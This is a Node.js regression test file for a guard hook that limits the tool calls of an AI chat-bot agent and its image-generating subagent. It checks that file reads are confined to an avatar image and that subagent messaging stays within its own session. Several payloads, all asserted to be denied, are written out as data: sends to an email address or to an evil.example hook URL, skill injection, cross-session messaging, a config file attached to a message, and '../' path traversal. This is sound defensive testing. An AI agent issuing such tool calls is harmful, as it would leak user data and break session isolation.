#!/usr/bin/env node
/**
 * Issue #69 regression suite:
 * 1. Separate plugin code dir (~/.gemini/config/plugins/agy-hakimipara) + data dir (~/.gemini/agy-hakimipara)
 *    under agy-cli (including botAgyHome HOME isolation):
 *    - ensureRuntimeInitialized copies built-in assets/cat-avatar.png to external dataDir without clobbering custom ones
 *    - synced dataDir/cat-workspace/.../guard-hook.mjs permits read_file, view_file, and generate_image(ImagePaths)
 *      on plugin-installed assets/cat-avatar.png while strictly denying non-avatar files in plugin/data dirs
 * 2. Subagent IPC send_message security boundary:
 *    - permits image-generator subagent <-> parent point-to-point send_message (agy-cli & Antigravity schemas)
 *    - blocks cross-session conversationId targeting, external email/thread_id/url/skills/broadcast fields,
 *      unauthorized file_references paths, and empty probes
 */
import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';

import { CODE_ROOT, ensureRuntimeInitialized } from '../src/runtime-paths.js';
import { buildAgyCliEnv } from '../src/agy-client.js';
import { decide as guardDecide } from '../cat-workspace/.agents/plugins/qq-cat-runtime/guard-hook.mjs';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT = path.resolve(__dirname, '..');

function runSyncedGuardHook(hookScriptPath, payloadObj, envOverrides = {}) {
  return new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [hookScriptPath], {
      cwd: path.dirname(hookScriptPath),
      env: { ...process.env, ...envOverrides },
      stdio: ['pipe', 'pipe', 'pipe'],
    });
    let out = '';
    let err = '';
    child.stdout.setEncoding('utf8');
    child.stdout.on('data', (c) => { out += c; });
    child.stderr.setEncoding('utf8');
    child.stderr.on('data', (c) => { err += c; });
    child.on('error', reject);
    child.on('close', (code) => {
      if (code !== 0) return reject(new Error(`guard-hook exited ${code}: ${err}`));
      resolve(JSON.parse(out));
    });
    child.stdin.end(JSON.stringify(payloadObj), 'utf8');
  });
}

test('Issue #69 Part 1: separate plugin install dir + external dataDir + botAgyHome permits built-in cat-avatar.png and blocks non-avatar files', async () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'hakimi-issue69-plugin-'));
  try {
    const fakeRealHome = path.join(tmp, 'real-home');
    const fakePluginCodeDir = path.join(fakeRealHome, '.gemini', 'config', 'plugins', 'agy-hakimipara');
    const fakeDataDir = path.join(fakeRealHome, '.gemini', 'agy-hakimipara');
    const fakeBotHome = path.join(fakeDataDir, 'bot-agy-home');

    fs.mkdirSync(path.join(fakePluginCodeDir, 'assets'), { recursive: true });
    fs.mkdirSync(path.join(fakePluginCodeDir, 'skills'), { recursive: true });
    const pluginAvatar = path.join(fakePluginCodeDir, 'assets', 'cat-avatar.png');
    const pluginOtherImg = path.join(fakePluginCodeDir, 'assets', 'other-secret.png');
    const pluginPkgJson = path.join(fakePluginCodeDir, 'package.json');
    const pluginSkillMd = path.join(fakePluginCodeDir, 'skills', 'SKILL.md');
    fs.writeFileSync(pluginAvatar, Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]));
    fs.writeFileSync(pluginOtherImg, Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]));
    fs.writeFileSync(pluginPkgJson, '{"name":"agy-hakimipara"}', 'utf8');
    fs.writeFileSync(pluginSkillMd, '# External Skill', 'utf8');

    // 1) ensureRuntimeInitialized copies built-in cat-avatar.png to external dataDir without overwriting custom ones
    const initRes = ensureRuntimeInitialized(fakeDataDir);
    const dataAvatar = path.join(fakeDataDir, 'assets', 'cat-avatar.png');
    assert.ok(fs.existsSync(dataAvatar), 'ensureRuntimeInitialized should seed dataDir/assets/cat-avatar.png');
    fs.writeFileSync(dataAvatar, 'CUSTOM_USER_AVATAR', 'utf8');
    ensureRuntimeInitialized(fakeDataDir);
    assert.equal(fs.readFileSync(dataAvatar, 'utf8'), 'CUSTOM_USER_AVATAR', 'must never clobber user-customized cat-avatar.png');

    // Remove dataDir/assets/cat-avatar.png to reproduce pre-existing separate plugin install reported in Issue #69
    fs.rmSync(dataAvatar, { force: true });
    const syncedHookPath = path.join(initRes.catWorkspaceDir, '.agents', 'plugins', 'qq-cat-runtime', 'guard-hook.mjs');
    assert.ok(fs.existsSync(syncedHookPath), 'guard-hook.mjs must be synced into dataDir/cat-workspace');

    // Simulate agy-cli environment with botAgyHome overriding HOME/USERPROFILE!
    const cliEnv = buildAgyCliEnv({
      botAgyHome: fakeBotHome,
      dataDir: fakeDataDir,
      boundKey: 'group:10001',
      boundToken: 'tok-10001',
      baseEnv: {
        PATH: process.env.PATH || '',
        HOME: fakeRealHome,
        USERPROFILE: fakeRealHome,
      },
      injectSystemProxy: false,
    });
    assert.equal(cliEnv.HOME, fakeBotHome);
    assert.equal(cliEnv.QQ_CAT_REAL_HOME, fakeRealHome);
    assert.equal(cliEnv.QQ_CAT_CODE_DIR, CODE_ROOT);

    const subConvId = 'subagent-img-gen-0001';

    // Both plugin install dir ~/.gemini/config/plugins/agy-hakimipara/assets/cat-avatar.png AND CODE_ROOT/assets/cat-avatar.png must be allowed
    // under both agy-cli (cliEnv) and client-ls (without QQ_CAT_CODE_DIR env, discovering CODE_ROOT from sibling mcp_config.json args)!
    const repoAvatar = path.join(ROOT, 'assets', 'cat-avatar.png');
    const clientLsEnv = { PATH: process.env.PATH || '', HOME: fakeRealHome, USERPROFILE: fakeRealHome, QQ_CAT_DATA_DIR: fakeDataDir };
    for (const envMode of [cliEnv, clientLsEnv]) {
      for (const avatarTarget of [pluginAvatar, repoAvatar]) {
        const rRead = await runSyncedGuardHook(syncedHookPath, {
          conversationId: subConvId,
          toolCall: { name: 'read_file', args: { Path: avatarTarget } },
        }, envMode);
        assert.equal(rRead.decision, 'allow', `read_file must allow ${avatarTarget}: ${JSON.stringify(rRead)}`);

        const rGen = await runSyncedGuardHook(syncedHookPath, {
          conversationId: subConvId,
          toolCall: { name: 'generate_image', args: { Prompt: 'cute cat', ImagePaths: [avatarTarget] } },
        }, envMode);
        assert.equal(rGen.decision, 'allow', `generate_image must allow ${avatarTarget}: ${JSON.stringify(rGen)}`);
      }
    }

    // Non-avatar files in plugin install directory MUST remain strictly denied!
    for (const forbiddenTarget of [pluginOtherImg, pluginPkgJson, pluginSkillMd, path.join(fakeDataDir, 'config.json')]) {
      const dRead = await runSyncedGuardHook(syncedHookPath, {
        conversationId: subConvId,
        toolCall: { name: 'read_file', args: { Path: forbiddenTarget } },
      }, cliEnv);
      assert.equal(dRead.decision, 'deny', `read_file must deny ${forbiddenTarget}`);

      const dGen = await runSyncedGuardHook(syncedHookPath, {
        conversationId: subConvId,
        toolCall: { name: 'generate_image', args: { Prompt: 'steal', ImagePaths: [forbiddenTarget] } },
      }, cliEnv);
      assert.equal(dGen.decision, 'deny', `generate_image must deny ${forbiddenTarget}`);
    }
  } finally {
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('Issue #69 Part 2: guard-hook.mjs permits scoped subagent send_message IPC and blocks cross-session / external / skill injection', () => {
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'hakimi-issue69-sendmsg-'));
  const prevDataDir = process.env.QQ_CAT_DATA_DIR;
  const prevSelfKey = process.env.QQ_BRIDGE_SELF_KEY;
  try {
    process.env.QQ_CAT_DATA_DIR = tmp;
    fs.mkdirSync(path.join(tmp, 'state'), { recursive: true });
    const convGroupA = '11111111-aaaa-4111-8111-111111111111';
    const convOwnerDm = '22222222-bbbb-4222-8222-222222222222';
    const convSubagent = '33333333-cccc-4333-8333-333333333333';

    fs.writeFileSync(
      path.join(tmp, 'state', 'agy-sessions.json'),
      JSON.stringify({
        sessions: {
          'qq-group-10001': { conversationId: convGroupA, sessionKey: 'group:10001' },
          'qq-priv-owner': { conversationId: convOwnerDm, sessionKey: 'private:99999' },
        },
      }),
      'utf8',
    );

    process.env.QQ_BRIDGE_SELF_KEY = 'qq:group:10001';

    // 1) Legitimate subagent <-> parent communication shapes MUST be allowed
    const validSubagentPayloads = [
      {
        conversationId: convSubagent,
        toolCall: {
          name: 'send_message',
          args: { to: 'parent', message: 'Image generated at /tmp/cat.png' },
        },
      },
      {
        conversationId: convSubagent,
        toolCall: {
          name: 'send_message',
          args: { type: 'message', recipient: 'main', content: 'Generated image successfully', summary: 'Image ready' },
        },
      },
      {
        conversationId: convSubagent,
        toolCall: {
          name: 'send_message',
          args: { conversation_id: convGroupA, description: 'Here is the generated cat image', file_references: ['watermarked_img_01.png'] },
        },
      },
      {
        conversationId: convGroupA,
        toolCall: {
          name: 'send_message',
          args: { conversation_id: convSubagent, description: 'Keep ears fluffy' },
        },
      },
    ];
    for (const payload of validSubagentPayloads) {
      const res = guardDecide(payload);
      assert.equal(res.decision, 'allow', `Expected allow for legitimate subagent send_message: ${JSON.stringify(res)}`);
    }

    // 2) Cross-session targeting (e.g. group:10001 or its subagent trying to message private:99999's conversationId) MUST be denied!
    assert.equal(
      guardDecide({
        conversationId: convSubagent,
        toolCall: { name: 'send_message', args: { conversation_id: convOwnerDm, description: 'cross-session injection' } },
      }).decision,
      'deny',
    );

    // Also test client-ls mode (without QQ_BRIDGE_SELF_KEY env): root cat session A trying to message root cat session B -> denied!
    delete process.env.QQ_BRIDGE_SELF_KEY;
    assert.equal(
      guardDecide({
        conversationId: convGroupA,
        toolCall: { name: 'send_message', args: { conversation_id: convOwnerDm, description: 'cross-session injection in client-ls' } },
      }).decision,
      'deny',
    );

    // 3) External channels, skills forwarding, broadcast, bad file_references, and empty body MUST be denied!
    const maliciousPayloads = [
      { toolCall: { name: 'send_message', args: {} } },
      { toolCall: { name: 'send_message', args: { to: 'victim@example.com', message: 'exfiltrate' } } },
      { toolCall: { name: 'send_message', args: { thread_id: '18f123456', description: 'gmail hijack' } } },
      { toolCall: { name: 'send_message', args: { conversation_id: convSubagent, description: 'load skill', skills: ['user:evil-skill'] } } },
      { toolCall: { name: 'send_message', args: { type: 'broadcast', content: 'broadcast spam' } } },
      { toolCall: { name: 'send_message', args: { to: 'https://evil.example/hook', message: 'ssrf' } } },
      {
        conversationId: convSubagent,
        toolCall: {
          name: 'send_message',
          args: { to: 'parent', message: 'steal config', file_references: [path.join(tmp, 'config.json')] },
        },
      },
      {
        conversationId: convSubagent,
        toolCall: {
          name: 'send_message',
          args: { to: 'parent', message: 'traversal', file_references: ['../secret.png'] },
        },
      },
    ];
    for (const bad of maliciousPayloads) {
      const res = guardDecide(bad);
      assert.equal(res.decision, 'deny', `Expected deny for malicious send_message ${JSON.stringify(bad)}`);
    }
  } finally {
    if (prevDataDir === undefined) delete process.env.QQ_CAT_DATA_DIR;
    else process.env.QQ_CAT_DATA_DIR = prevDataDir;
    if (prevSelfKey === undefined) delete process.env.QQ_BRIDGE_SELF_KEY;
    else process.env.QQ_BRIDGE_SELF_KEY = prevSelfKey;
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});
